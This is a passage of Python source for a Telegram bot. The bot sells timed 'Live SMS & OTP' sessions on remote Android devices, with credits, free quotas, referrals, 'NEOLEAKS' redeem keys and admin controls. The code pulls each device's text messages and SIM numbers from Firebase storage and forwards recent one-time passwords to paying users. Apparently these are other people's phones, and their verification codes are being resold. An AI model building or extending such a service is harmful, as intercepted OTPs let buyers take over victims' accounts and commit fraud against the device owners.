            device = next((d for d in devices if d.id == dev_id), None)
            if not device:
                await query.answer("❌ Device not found!", show_alert=True)
                return

            cleanup_expired_sessions()
            now = time.time()
            PAUSED_USERS.discard(chat_id)
            sess = DEVICE_SESSIONS.get(chat_id)
            is_active = (sess and sess.get("device_id") == dev_id and now < sess.get("expires_at", 0))
            is_admin_user = (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS or (not is_main_bot and is_admin))

            ACTIVE_DEVICE_MAP[dev_id] = device
            if is_admin_user:
                DEVICE_SESSIONS[chat_id] = {
                    "device_id": dev_id,
                    "sms_path": getattr(device, "sms_path", f"messages/{dev_id}"),
                    "base_url": getattr(device, "base_url", ""),
                    "db_tag": getattr(device, "db_tag", ""),
                    "name": getattr(device, "name", "Android"),
                    "numbers": getattr(device, "numbers", []),
                    "operators": getattr(device, "operators", {}),
                    "bot_token": bot_token,
                    "connected_at": now,
                    "expires_at": now + 86400,
                    "is_free": True
                }
                sess = DEVICE_SESSIONS[chat_id]
                await query.answer("✅ Connected to Live SMS (Admin Access)", show_alert=False)
            elif is_pay_request:
                user_data = users_db.setdefault(chat_id, _new_user_record(query.from_user))
                bal = user_data.get("coins", 0)
                if bal < DEVICE_COST:
                    await query.answer(f"❌ Insufficient balance! {DEVICE_COST} Credits required.", show_alert=True)
                    ins_text, ins_kb = build_insufficient_balance_msg(bal, dev_id)
                    await safe_edit(query, ins_text, reply_markup=ins_kb)
                    return

                user_data["coins"] = bal - DEVICE_COST
                DEVICE_SESSIONS[chat_id] = {
                    "device_id": dev_id,
                    "sms_path": getattr(device, "sms_path", f"messages/{dev_id}"),
                    "base_url": getattr(device, "base_url", ""),
                    "db_tag": getattr(device, "db_tag", ""),
                    "name": getattr(device, "name", "Android"),
                    "numbers": getattr(device, "numbers", []),
                    "operators": getattr(device, "operators", {}),
                    "bot_token": bot_token,
                    "connected_at": now,
                    "expires_at": now + DEVICE_SESSION_DURATION,  # 3600 (1 Hour)
                    "is_free": False
                }
                sess = DEVICE_SESSIONS[chat_id]
                await save_data_async()
                await query.answer(f"✅ {DEVICE_COST} Credits deducted! 1 Hour Live Access Activated.", show_alert=True)
            elif not is_active:
                if FREE_BOT_MODE:
                    user_free = get_user_free_usage(chat_id)
                    used_devs = user_free.setdefault("devices", [])
                    daily_limit = get_user_daily_limit(chat_id)
                    if dev_id not in used_devs:
                        if len(used_devs) >= daily_limit:
                            user_data = users_db.setdefault(chat_id, _new_user_record(query.from_user))
                            bal = user_data.get("coins", 0)
                            refs = all_users.get(chat_id, {}).get("referrals", 0)

                            exhausted_text = (
                                f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> <b>DAILY FREE QUOTA EXHAUSTED</b>\n'
                                f"━━━━━━━━━━━━━━━━━━\n"
                                f"You have used your free quota of <b>{daily_limit}/{daily_limit} devices</b> for today.\n\n"
                                f'<tg-emoji emoji-id="5042264341051605743">💡</tg-emoji> <b>Want more devices?</b>\n'
                                f"• Refer 5 friends to get +1 extra device per day forever!\n"
                                f"• Or purchase VIP balance from Admin.\n\n"
                                f'<tg-emoji emoji-id="6311795728163280729">👉</tg-emoji> <b>Your Referrals:</b> {refs}\n\n'
                                f"Tap <b>Refer & Earn</b> below to get your referral link!"
                            )

                            kb_rows = []
                            if bal >= DEVICE_COST:
                                kb_rows.append([InlineKeyboardButton(f"Unlock with {DEVICE_COST} Credits (1 Hour)", callback_data=f"pay_dev:{dev_id}")])
                            kb_rows.append([InlineKeyboardButton("Refer & Earn", callback_data="referral_info", icon_custom_emoji_id="5411231181721070461")])
                            kb_rows.append([
                                InlineKeyboardButton("Buy Balance (Admin)", url=OWNER_CONTACT_URL),
                                InlineKeyboardButton("Redeem Key", callback_data="redeem_info")
                            ])
                            kb_rows.append([InlineKeyboardButton("Back to Menu", callback_data="home", icon_custom_emoji_id="5967619945532494648")])

                            await query.answer(f"❌ Daily quota used! ({daily_limit}/{daily_limit} devices)", show_alert=True)
                            await safe_edit(query, exhausted_text, reply_markup=InlineKeyboardMarkup(kb_rows))
                            return
                        used_devs.append(dev_id)

                    DEVICE_SESSIONS[chat_id] = {
                        "device_id": dev_id,
                        "sms_path": getattr(device, "sms_path", f"messages/{dev_id}"),
                        "base_url": getattr(device, "base_url", ""),
                        "db_tag": getattr(device, "db_tag", ""),
                        "name": getattr(device, "name", "Android"),
                        "numbers": getattr(device, "numbers", []),
                        "operators": getattr(device, "operators", {}),
                        "bot_token": bot_token,
                        "connected_at": now,
                        "expires_at": now + 1800,  # 30 Minutes
                        "is_free": True
                    }
                    sess = DEVICE_SESSIONS[chat_id]
                    await save_data_async()
                    await query.answer("🎁 Free Live SMS Connected (30 Mins)!", show_alert=False)
                else:
                    # Paid Mode: ₹10 / 10 Credits required (1 Hour)
                    user_data = users_db.setdefault(chat_id, _new_user_record(query.from_user))
                    bal = user_data.get("coins", 0)
                    if bal < DEVICE_COST:
                        await query.answer(f"❌ Insufficient balance! {DEVICE_COST} Credits required.", show_alert=True)
                        ins_text, ins_kb = build_insufficient_balance_msg(bal, dev_id)
                        await safe_edit(query, ins_text, reply_markup=ins_kb)
                        return

                    user_data["coins"] = bal - DEVICE_COST
                    DEVICE_SESSIONS[chat_id] = {
                        "device_id": dev_id,
                        "sms_path": getattr(device, "sms_path", f"messages/{dev_id}"),
                        "base_url": getattr(device, "base_url", ""),
                        "db_tag": getattr(device, "db_tag", ""),
                        "name": getattr(device, "name", "Android"),
                        "numbers": getattr(device, "numbers", []),
                        "operators": getattr(device, "operators", {}),
                        "bot_token": bot_token,
                        "connected_at": now,
                        "expires_at": now + DEVICE_SESSION_DURATION,  # 1 Hour
                        "is_free": False
                    }
                    sess = DEVICE_SESSIONS[chat_id]
                    await save_data_async()
                    await query.answer(f"✅ {DEVICE_COST} Credits deducted! 1 Hour Live Access Activated.", show_alert=True)
            else:
                if sess:
                    sess["sms_path"] = getattr(device, "sms_path", f"messages/{dev_id}")
                    sess["base_url"] = getattr(device, "base_url", "")
                    sess["db_tag"] = getattr(device, "db_tag", "")
                    sess["name"] = getattr(device, "name", "Android")
                    sess["numbers"] = getattr(device, "numbers", [])
                    sess["operators"] = getattr(device, "operators", {})
                    sess["bot_token"] = bot_token
                await query.answer("✅ Live SMS Log", show_alert=False)

            # Mark genuinely old messages (> 5 mins / 300s) on this device as seen in seen_ids
            try:
                curr_smss = await fb_get(f"{device.sms_path}?orderBy=%22%24key%22&limitToLast=25", device.base_url)
                if isinstance(curr_smss, dict):
                    now_click = time.time()
                    for k, v in curr_smss.items():
                        if isinstance(v, dict):
                            _, _, _, pts = parse_sms_datetime(v)
                            if pts and (now_click - pts) <= 300 and (now_click - pts) >= -120:
                                continue
                        seen_ids.add(seen_key(device.id, str(k)))
            except Exception:
                pass

            user_focus.setdefault(bot_token, {})[chat_id] = dev_id
            label = device_label(device)
            left_secs = max(0, int((sess["expires_at"] if sess else (now + 1800)) - now))
            left_mins = left_secs // 60
            hours = left_mins // 60
            mins = left_mins % 60
            session_str = f"{hours}h {mins}m left" if hours else f"{mins}m left"

            smss = await get_device_sms(device, limit=15)
            if sess and device.sms_path:
                sess["sms_path"] = device.sms_path

            # Realtime Dispatch: Immediately forward all recent OTPs / SMS from 1-5 mins before tapping!
            if smss:
                recent_smss = []
                now_check = time.time()
                for sms_item in smss:
                    _, _, _, pts = parse_sms_datetime(sms_item)
                    if pts and (now_check - pts) <= 300 and (now_check - pts) >= -120:
                        recent_smss.append(sms_item)
                
                recent_smss.sort(key=lambda s: parse_sms_datetime(s)[3] or 0)
                for r_sms in recent_smss:
                    k_cand = r_sms.get("_key") or r_sms.get("id") or r_sms.get("timestamp") or f"{r_sms.get('sender')}_{str(r_sms.get('body') or '')[:30]}"
                    sk = seen_key(device.id, str(k_cand))
                    seen_ids.add(sk)
                    await _forward_sms(device, r_sms, target_user_id=chat_id)

            if chat_id in PAUSED_USERS:
                dis_btn = InlineKeyboardButton("Reconnect", callback_data=f"dev_reconnect:{dev_id}", style="primary", icon_custom_emoji_id="5215522595922779944")
            else:
                dis_btn = InlineKeyboardButton("Disconnect", callback_data=f"dev_disconnect:{dev_id}", style="primary", icon_custom_emoji_id="5967619945532494648")

            if not smss:
                device.has_sms = False
                device.status = "offline"
                await safe_edit(query,
                    f'<tg-emoji emoji-id="5253742260054409879">📩</tg-emoji> <b>LIVE SMS LOG</b>\n'
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f'<tg-emoji emoji-id="5260291556899831755">📱</tg-emoji> <b>Device:</b> <code>{label}</code>\n'
                    f'<tg-emoji emoji-id="5794362687093740845">🟡</tg-emoji> <b>Status:</b> Waiting for SMS | <tg-emoji emoji-id="5267421370114914946">⏳</tg-emoji> <b>Session:</b> <b>{session_str}</b>\n'
                    f"━━━━━━━━━━━━━━━━━━\n\n"
                    f"<blockquote expandable>📭 <i>No messages have arrived on this device yet.\n"
                    f"As soon as a new OTP or SMS arrives, it will be updated here live!</i></blockquote>",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("Refresh Live SMS", callback_data=f"msgs:{dev_id}", icon_custom_emoji_id="5370715282044100355", style="primary"), dis_btn],
                        [InlineKeyboardButton("Back to Device", callback_data=f"sel:{dev_id}", icon_custom_emoji_id="5967619945532494648", style="primary"), InlineKeyboardButton("Back to Menu", callback_data="home", icon_custom_emoji_id="5208748315805499400", style="primary")]
                    ])
                )
                return

            header = (
                f'<tg-emoji emoji-id="5253742260054409879">📩</tg-emoji> <b>LIVE SMS & OTP LOG</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f'<tg-emoji emoji-id="5260291556899831755">📱</tg-emoji> <b>Device:</b> <code>{label}</code>\n'
                f'<tg-emoji emoji-id="5794362687093740845">🟢</tg-emoji> <b>Status:</b> Online | <tg-emoji emoji-id="5267421370114914946">⏳</tg-emoji> <b>Session:</b> <b>{session_str}</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n\n"
            )
            body_parts, otp_buttons, seen_otps = [], [], set()
            accumulated_len = len(header)

            for sms in smss:
                block, otp = format_sms_block(sms, device)
                block_len = len(block) + 12
                if accumulated_len + block_len > 3400:
                    break
                body_parts.append(block)
                accumulated_len += block_len
                if otp and otp not in seen_otps:
                    seen_otps.add(otp)
                    otp_buttons.append([InlineKeyboardButton(f"Copy OTP: {otp}", callback_data=f"cp:{otp}", icon_custom_emoji_id="6071083332576218598")])

            if seen_otps:
                users_db.setdefault(chat_id, {})["otp_count"] = users_db.get(chat_id, {}).get("otp_count", 0) + len(seen_otps)

            full_text = header + "\n\n".join(body_parts)
            if len(full_text) > 3900:
                full_text = full_text[:3850] + "..."

            if chat_id in PAUSED_USERS:
                dis_btn = InlineKeyboardButton("Reconnect", callback_data=f"dev_reconnect:{dev_id}", style="primary", icon_custom_emoji_id="5215522595922779944")
            else:
                dis_btn = InlineKeyboardButton("Disconnect", callback_data=f"dev_disconnect:{dev_id}", style="primary", icon_custom_emoji_id="5967619945532494648")

            otp_buttons.append([
                InlineKeyboardButton("Refresh Live SMS", callback_data=f"msgs:{dev_id}", icon_custom_emoji_id="5370715282044100355", style="primary"),
                dis_btn
            ])
            otp_buttons.append([
                InlineKeyboardButton("Back to Device", callback_data=f"sel:{dev_id}", icon_custom_emoji_id="5967619945532494648", style="primary"),
                InlineKeyboardButton("Back to Menu", callback_data="home", icon_custom_emoji_id="5208748315805499400", style="primary")
            ])
            await safe_edit(query, full_text, reply_markup=InlineKeyboardMarkup(otp_buttons))
            return

        if data.startswith("info:"):
            dev_id = data[5:]
            device = next((d for d in devices if d.id == dev_id), None)
            if not device:
                await query.answer("❌ Device not found!", show_alert=True)
                return

            status = "🟢 Online" if device.status == "online" else "🔴 Offline"
            bat = f"{bat_emoji(device.battery)} {device.battery}%"

            if not device.numbers:
                try:
                    for endpoint in (f"All_Users/simDetails/{dev_id}", f"user_data/{dev_id}", f"clients/{dev_id}"):
                        extra_data = await fb_get(endpoint, device.base_url)
                        if isinstance(extra_data, dict):
                            found, found_ops = extract_device_sim_info(extra_data)
                            if found:
                                device.numbers = found[:2]
                                device.merge_operators(found_ops)
                                break
                except Exception:
                    pass

            device.numbers = device.numbers[:2]

            for i, num in enumerate(device.numbers):
                op = device.get_operator(num=num, slot=i)
                if not op:
                    c_op = detect_carrier_from_number(num)
                    if c_op:
                        device.merge_operators({"slots": [c_op], "numbers": {num: c_op}})

            sim_lines = ""
            if device.numbers:
                for i, num in enumerate(device.numbers, 1):
                    op = device.get_operator(num=num, slot=i-1) if hasattr(device, "get_operator") else ""
                    if not op:
                        op = detect_carrier_from_number(num)
                    lbl = f"{op} Number" if op else f"SIM {i} Number"
                    sim_lines += f'<tg-emoji emoji-id="6138853050309150669">📱</tg-emoji> <b>{lbl}:</b> <code>{num}</code>\n'
            else:
                op = device.get_operator(slot=0) if hasattr(device, "get_operator") else ""
                lbl = f"{op} (Active Receiving Line)" if op else "Active Receiving Line"
                sim_lines = f'<tg-emoji emoji-id="6138853050309150669">📱</tg-emoji> <b>SIM Slot:</b> <code>{lbl}</code>\n'

            info_text = (device.device_info or "").strip()
            if not info_text:
                info_text = f"Device Model: {device.name}\nDevice ID: {device.id}\nServer: {device.db_tag}"
            clean_info = html.escape(info_text)

            text = (
                f"ℹ️ <b>DEVICE SPECIFICATIONS</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"📱 <b>Model Name:</b> <b>{html.escape(device.name)}</b>\n"
                f"📶 <b>Connection:</b> {status}\n"
                f"🔋 <b>Battery Life:</b> {bat}\n"
                f"🗄 <b>Connected Server:</b> <code>{device.db_tag}</code>\n"
                f"{sim_lines}"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"📋 <b>Technical Details:</b>\n"
                f"<blockquote expandable>{clean_info}</blockquote>"
            )

            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("View Live SMS & OTPs", callback_data=f"msgs:{dev_id}")],
                [InlineKeyboardButton("Back to Device", callback_data=f"sel:{dev_id}"), InlineKeyboardButton("Back to Menu", callback_data="home")]
            ])
            await safe_edit(query, text, reply_markup=kb)
            return

    except Exception as e:
        tlog(f"❌ Callback error [{data}]: {e}")
        try: await query.message.reply_text("⚠️ An error occurred, please try again.")
        except: pass

# ═══════════════════════════════════════════════════════
#  TEXT MESSAGE HANDLER
# ═══════════════════════════════════════════════════════

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE, override_text: Optional[str] = None) -> None:
    global DAILY_FREE_APP_OTP_LIMIT, APP_REFERRAL_REQ, DISABLED_APPS, APP_OTP_COUNTS, AUTO_PROMO_ENABLED, AUTO_PROMO_INTERVAL_MINS, OTP_LOG_GROUP_ID
    if not update.effective_chat or not update.message:
        return
    # Ignore group chats for general text so bot does not respond in groups unless addressed
    if update.effective_chat.type != ChatType.PRIVATE and not override_text:
        return
    chat_id = update.effective_chat.id
    text    = (override_text or update.message.text or update.message.caption or "").strip()
    bot_token = ctx.bot.token
    
    is_main_bot = (bot_token == TOKEN)

    if not is_main_bot:
        if bot_token not in CLONES: return
        if time.time() > CLONES[bot_token]["expiry"]:
            await update.message.reply_text("Your subscription has expired, bot disabled.", parse_mode="HTML")
            return
        users_db = CLONES[bot_token]["users"]
        is_admin = (chat_id == CLONES[bot_token]["creator"]) or (chat_id in ADMIN_IDS) or (chat_id in HIDDEN_ADMIN_IDS)
    else:
        users_db = all_users
        is_admin = (chat_id in ADMIN_IDS) or (chat_id in HIDDEN_ADMIN_IDS)

    if is_under_maintenance(chat_id, is_admin):
        await update.message.reply_text(
            f"🔧 <b>Bot Under Maintenance</b>\n━━━━━━━━━━━━━━━━━━\n{MAINTENANCE_MSG}\n\n<i>Our system is currently being upgraded. Please check back later!</i>",
            parse_mode="HTML"
        )
        return

    if users_db.get(chat_id, {}).get("banned"): return
    
    await send_bonus_if_applicable(ctx, chat_id, users_db, is_main_bot)

    if (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS) and text.startswith("/ban "):
        try:
            target_id = int(text.split(" ")[1])
            if target_id in users_db:
                users_db[target_id]["banned"] = True
                DEVICE_SESSIONS.pop(target_id, None)
                user_focus.setdefault(bot_token, {}).pop(target_id, None)
                await save_data_async()
                await update.message.reply_text(f"🚫 <b>User <code>{target_id}</code> banned from the bot.</b>", parse_mode="HTML")
                try:
                    await ctx.bot.send_message(target_id, "🚫 <b>You have been banned from using this bot by Admin.</b>", parse_mode="HTML")
                except Exception:
                    pass
            else: await update.message.reply_text("❌ User not found.")
        except: pass
        return
        
    if (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS) and text.startswith("/unban "):
        try:
            target_id = int(text.split(" ")[1])
            if target_id in users_db:
                users_db[target_id]["banned"] = False
                await save_data_async()
                await update.message.reply_text(f"✅ <b>User <code>{target_id}</code> unbanned.</b>", parse_mode="HTML")
                try:
                    await ctx.bot.send_message(target_id, "✅ <b>You have been unbanned by Admin! You can now use the bot.</b>", parse_mode="HTML")
                except Exception:
                    pass
            else: await update.message.reply_text("❌ User not found.")
        except: pass
        return

    if (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS) and (text.startswith("/clearcredit ") or text.startswith("/resetcredit ") or text.startswith("/clearrupees ")):
        try:
            target_id = int(text.split(" ")[1])
            if target_id in users_db:
                old_bal = users_db[target_id].get("coins", 0)
                users_db[target_id]["coins"] = 0
                await save_data_async()
                await update.message.reply_text(
                    f"✅ <b>User Credit Khatam / Cleared!</b>\n"
                    f"👤 User: <code>{target_id}</code>\n"
                    f"💰 Old Balance: ₹{old_bal}\n"
                    f"💰 New Balance: ₹0",
                    parse_mode="HTML"
                )
                try:
                    await ctx.bot.send_message(
                        target_id,
                        "⚠️ <b>Your wallet balance has been reset to ₹0 by Admin.</b>",
                        parse_mode="HTML"
                    )
                except Exception:
                    pass
            else:
                await update.message.reply_text("❌ User not found.")
        except:
            pass
        return

    if (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS) and (text.startswith("/setcredit ") or text.startswith("/setrupees ")):
        try:
            pts = text.split()
            target_id = int(pts[1])
            amount = max(0, int(pts[2]))
            if target_id in users_db:
                users_db[target_id]["coins"] = amount
                await save_data_async()
                await update.message.reply_text(
                    f"✅ <b>User Credit Set!</b>\n"
                    f"👤 User: <code>{target_id}</code>\n"
                    f"💰 New Balance: ₹{amount}",
                    parse_mode="HTML"
                )
                try:
                    await ctx.bot.send_message(
                        target_id,
                        f"💰 <b>Your wallet balance has been updated to ₹{amount} by Admin.</b>",
                        parse_mode="HTML"
                    )
                except Exception:
                    pass
            else:
                await update.message.reply_text("❌ User not found.")
        except:
            pass
        return

    if (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS) and text.startswith("/deldevice"):
        target_dev_id = text.replace("/deldevice", "").strip()
        if not target_dev_id:
            await update.message.reply_text("Usage: <code>/deldevice &lt;device_id&gt;</code>", parse_mode="HTML")
            return
        wait_m = await update.message.reply_text("⏳ <i>Deleting device from Firebase and system...</i>", parse_mode="HTML")
        ok, msg = await delete_device_by_id(target_dev_id)
        try: await wait_m.delete()
        except: pass
        await update.message.reply_text(f"✅ <b>Device Deleted:</b>\n{msg}", parse_mode="HTML")
        return

    if is_spamming(chat_id): return

    if is_main_bot and FORCE_JOIN_ENABLED and FORCE_JOIN_CHANNELS:
        if not (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS or is_admin):
            if not users_db.get(chat_id, {}).get("verified"):
                not_joined = await check_membership(bot_token, ctx.bot, chat_id)
                if not_joined:
                    await send_join_prompt(update, is_main_bot)
                    return
                else:
                    users_db.setdefault(chat_id, {})["verified"] = True
                    if is_main_bot:
                        asyncio.create_task(credit_referral_reward(chat_id, ctx.bot))
                    asyncio.create_task(save_data_async())

    clean_text = _strip_button_emojis(text)
    clean_lower = clean_text.lower()

    if clean_lower in ("my devices", "mydevices") or clean_text in ("My Devices", "mydevices") or text in ("My Devices", "📱 My Devices", "📲 My Devices", "/mydevices"):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        pending_action.pop(chat_id, None)
        text_out, kb = build_my_devices_text(chat_id)
        await update.message.reply_text(text_out, reply_markup=kb, parse_mode="HTML")
        return

    if clean_lower in ("feedback",) or clean_text in ("Feedback", "feedback") or text in ("Feedback", "💬 Feedback", "👍 Feedback", "/feedback"):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        pending_action[chat_id] = {"action": "feedback_photo"}
        await update.message.reply_text(
            f'<tg-emoji emoji-id="5967731730646308436">💬</tg-emoji> <b>COMMUNITY FEEDBACK &amp; PROOF</b>\n'
            f"━━━━━━━━━━━━━━━━━━\n\n"
            f"Please send a <b>photo / screenshot proof</b> of your received OTP or service.\n\n"
            f"<i>After sending the photo, you will be prompted to type your feedback text.</i>\n\n"
            f"❌ Send /cancel to cancel.",
            parse_mode="HTML"
        )
        return

    if clean_lower in ("refer & earn", "refer", "invite") or clean_text in ("Refer & Earn", "refer", "invite") or text in ("Refer & Earn", "🎁 Refer & Earn", "/refer", "/invite"):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        pending_action.pop(chat_id, None)
        text_out, kb = build_referral_info_text(chat_id)
        await update.message.reply_text(text_out, reply_markup=kb, parse_mode="HTML")
        return

    if clean_lower in ("get number", "get numbers", "numbers", "number", "devices list", "devices", "all numbers", "device list") or clean_text in ("Get Number", "Get Numbers", "Numbers", "Devices List") or text in ("Get Number", "📱 Get Number", "/numbers", "/getnumber", "/devices") or text.strip().lower() in ("get number", "numbers"):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        pending_action.pop(chat_id, None)
        text_out = build_app_menu_text(chat_id)
        kb = build_app_menu_keyboard(is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS, chat_id=chat_id)
        await update.message.reply_text(text_out, reply_markup=kb, parse_mode="HTML")
        return

    if clean_lower in ("search number", "search", "find") or clean_text in ("Search Number", "search", "find") or text in ("Search Number", "🔍 Search Number", "🔎 Search Number", "/search", "/find"):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        if not (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS or is_admin):
            await update.message.reply_text("⛔️ <b>Access Denied:</b> Search Number is restricted to Admins only.", parse_mode="HTML")
            return
        pending_action[chat_id] = {"action": "search_number"}
        await update.message.reply_text(
            "<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
            f'<b>┃       <tg-emoji emoji-id="5206473031110631274">🔎</tg-emoji> SEARCH NUMBER        ┃</b>\n'
            "<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
            "Type the number you want to find below:\n\n"
            f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> <b>Cancel:</b> <code>/cancel</code>',
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Cancel", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648", style="danger")]]),
            parse_mode="HTML"
        )
        return

    if clean_lower in ("bot status", "status", "stats") or clean_text in ("Bot Status", "Status", "Stats", "status", "stats") or text in ("Bot Status", "📊 Bot Status", "Status", "Stats", "/status", "/stats"):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        if not (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            await update.message.reply_text("⛔️ <b>Access Denied:</b> Bot stats are restricted to Admins only.", parse_mode="HTML")
            return
        devices = await get_all_devices(bot_token)
        status_text = build_bot_status_text(devices)
        await update.message.reply_text(status_text, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Refresh Status", callback_data="cmd_status", icon_custom_emoji_id="5370715282044100355", style="primary"), InlineKeyboardButton("Close", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648", style="danger")]]), parse_mode="HTML")
        return

    if clean_lower in ("recent otps", "otps", "recent") or clean_text in ("Recent OTPs", "otps", "recent") or text in ("Recent OTPs", "🔑 Recent OTPs", "/otps", "/recent"):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        wait_msg = await update.message.reply_text("⏳ Fetching Recent Global OTPs...", parse_mode="HTML")
        devices = await get_all_devices(bot_token)
        found = []
        for d in devices:
            smss = await get_device_sms(d, 20)
            for sms in smss:
                body = sms.get("body") or sms.get("message") or sms.get("text") or ""
                otp  = extract_otp(body)
                if otp: found.append((otp, device_label(d), sms.get("sender") or "?", sms_date(sms), d.db_tag))
            if len(found) >= 10: break
        
        if not found:
            await wait_msg.edit_text("📭 No recent OTPs found.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Close", callback_data="close_msg", style="danger")]]), parse_mode="HTML")
            return
        
        otp_text = (
            "<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
            "<b>┃       🔑 RECENT OTPS          ┃</b>\n"
            "<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
        )
        for otp, label, sender, date, tag in found[:10]:
            otp_text += f"• <code>{otp}</code> — {label} ({sender}) [{tag}] — {date}\n"
        await wait_msg.edit_text(otp_text, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Close", callback_data="close_msg", style="danger")]]), parse_mode="HTML")
        return

    if (clean_lower in ("buy vip", "vip") or text in ("👑 Buy VIP (₹20)", "👑 Buy VIP (20 Coins)", "Buy VIP", "/vip")) and is_main_bot:
        access_desc = "Bot is currently in <b>FREE MODE</b>! You can go directly to <b>📱 Devices List</b> to connect up to 3 free online devices per day (30 minutes each)." if FREE_BOT_MODE else f"You can go directly to <b>📱 Devices List</b> to connect to any online device for <b>₹{DEVICE_COST}</b> (<b>2 Hours</b> access)!"
        await update.message.reply_text(
            f"ℹ️ <b>DEVICE ACCESS SYSTEM:</b>\n━━━━━━━━━━━━━━━━━━\n"
            f"VIP subscription is no longer required!\n"
            f"{access_desc}",
            parse_mode="HTML"
        )
        return

    if (clean_lower in ("redeem key", "redeem", "key") or clean_text in ("Redeem Key", "redeem", "key") or text in ("Redeem Key", "🔑 Redeem Key", "/redeem", "/key")) and is_main_bot:
        pending_action[chat_id] = {"action": "redeem_key"}
        await update.message.reply_text(
            f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
            f'<b>┃        <tg-emoji emoji-id="5420094143089111506">🗝</tg-emoji> REDEEM KEY          ┃</b>\n'
            f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
            f'<tg-emoji emoji-id="5039539210072097557">👑</tg-emoji> <b>Admin:</b> <a href="{OWNER_CONTACT_URL}">@{OWNER_USERNAME}</a>\n\n'
            f'<tg-emoji emoji-id="5967321939226661090">📝</tg-emoji> <i>Send your redeem key below in the chat:</i>\n'
            f"<code>NEOLEAKSXXXXXX</code>\n\n"
            f"Or command: <code>/redeem NEOLEAKS-XXXXXXXXXXXX</code>\n\n"
            f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> Cancel: <code>/cancel</code>',
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("Contact Admin", url=OWNER_CONTACT_URL, style="primary")],
                [InlineKeyboardButton("Cancel", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648", style="danger")]
            ]),
            parse_mode="HTML"
        )
        return

    if clean_lower in ("leaderboard", "top") or clean_text in ("Leaderboard", "leaderboard", "top") or text in ("Leaderboard", "🏆 Leaderboard", "/leaderboard", "/top"):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        text_lb, kb_lb = build_leaderboard_text_and_kb(bot_token, chat_id)
        await update.message.reply_text(text_lb, reply_markup=kb_lb, parse_mode="HTML")
        return

    if clean_lower in ("my profile", "profile", "me") or clean_text in ("My Profile", "profile", "me") or text in ("My Profile", "👤 My Profile", "/profile", "/me"):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        user_data = users_db.get(chat_id, {})
        role = "Admin" if (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS or (not is_main_bot and is_admin)) else "User"
        now = time.time()
        sess = DEVICE_SESSIONS.get(chat_id)
        if sess and now < sess.get("expires_at", 0):
            left_m = int((sess["expires_at"] - now) // 60)
            dev_str = f"Active (<code>{sess.get('device_id', '')[:8]}</code>) — {left_m}m left"
        else:
            dev_str = "No active device"

        uf = get_user_free_usage(chat_id)
        free_used = len(uf.get("devices", []))
        free_otps_today = uf.get("app_otps", 0)
        u_refs = user_data.get("referrals", 0)

        prof_text = (
            f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
            f'<b>┃        <tg-emoji emoji-id="6100244356629792178">👀</tg-emoji> MY PROFILE          ┃</b>\n'
            f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
            f'<tg-emoji emoji-id="5368390738369338654">❄️</tg-emoji> <b>Name     :</b> <b>{user_data.get("name", "Unknown")}</b>\n'
            f'<tg-emoji emoji-id="6068610874522735901">⭐</tg-emoji> <b>User ID  :</b> <code>{chat_id}</code>\n'
            f'<tg-emoji emoji-id="5413879192267805083">🗓</tg-emoji> <b>Joined   :</b> <i>{user_data.get("joined_at", "N/A")}</i>\n'
            f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f'<tg-emoji emoji-id="5409048419211682843">💵</tg-emoji> <b>Wallet Balance :</b> <code>₹{user_data.get("coins", 0)}</code>\n'
            f'<tg-emoji emoji-id="5350809882448667260">🌐</tg-emoji> <b>Device Session :</b> {dev_str}\n'
            f'<tg-emoji emoji-id="5411231181721070461">🎁</tg-emoji> <b>Free App OTPs Today:</b> <code>{free_otps_today}/{DAILY_FREE_APP_OTP_LIMIT} used</code>\n'
